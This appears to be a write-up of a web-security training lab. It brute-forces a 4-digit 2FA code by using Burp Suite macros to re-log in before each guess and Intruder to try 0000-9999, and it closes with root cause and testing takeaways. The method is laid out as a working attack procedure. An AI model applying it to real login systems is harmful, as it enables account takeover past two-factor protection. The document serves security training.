
## Lab Objective

Bypass 2FA protection and access Carlos's account by brute-forcing the OTP code.

---

## Authentication Flow

The login process:

1. `GET /login`
    
2. `POST /login`
    
3. `GET /login2`
    
4. `POST /login2` (OTP verification)
    
5. Account page
    

---

## Observations

- The application uses a 4-digit OTP code.
    

Example:

```
0000 - 9999
```

- After entering wrong OTP codes multiple times, the user gets logged out.
    
- The OTP verification endpoint does not have effective brute-force protection.
    
- Every login generates:
    
    - New `session` cookie
        
    - New `csrf` token
        

---

## Testing

### Normal Login

Successful login response:

```http
POST /login

HTTP/2 302 Found

Location: /login2

Set-Cookie:
session=<new_session>
```

The user is redirected to the OTP page.

---

## Problem

When trying to brute-force OTP directly:

```
POST /login2
```

the application logs the user out after several failed attempts.

---

# Exploitation

## 1. Create Burp Macro

Used Burp Session Handling Rules to automatically log in before every OTP attempt.

Macro requests:

```
GET /login

POST /login
username=carlos
password=<password>

GET /login2
```

The macro was tested successfully.

Final response:

```
Please enter your 4-digit security code
```

---

## 2. Configure Session Handling

Created Session Handling Rule:

```
Settings
 ↓
Sessions
 ↓
Session Handling Rules
 ↓
Add
```

Action:

```
Run a macro
```

Scope:

```
Include all URLs
```

---

## 3. Intruder Setup

Sent:

```
POST /login2
```

to Intruder.

Payload position:

```
mfa-code=§0000§
```

Payload type:

```
Numbers
```

Range:

```
0000 - 9999
```

Settings:

```
Min integer digits: 4
Max fraction digits: 0
```

---

## 4. Resource Pool

Because every request requires a new login session:

```
Maximum concurrent requests = 1
```

This ensures:

```
Login
 ↓
Get new session + csrf
 ↓
Try OTP
```

---

## Finding the Valid OTP

Most responses:

```
HTTP 200

Incorrect security code
```

Successful OTP:

```
HTTP 302

Location: /my-account
```

The successful request provided access to Carlos's account.

---

# Vulnerability Root Cause

The application has broken 2FA logic because:

- OTP has only 4 digits.
    
- No proper rate limiting on OTP verification.
    
- The application allows automated OTP guessing.
    
- Logout protection can be bypassed using Burp Macro.
    

---

# Impact

An attacker with valid username/password can:

- Brute-force the OTP.
    
- Bypass 2FA.
    
- Take over the victim account.
    

---

# Key Takeaways

When testing 2FA always check:

- OTP length.
    
- Rate limiting.
    
- Account lockout.
    
- Session binding.
    
- CSRF handling.
    
- Possibility of automating login flow.
- 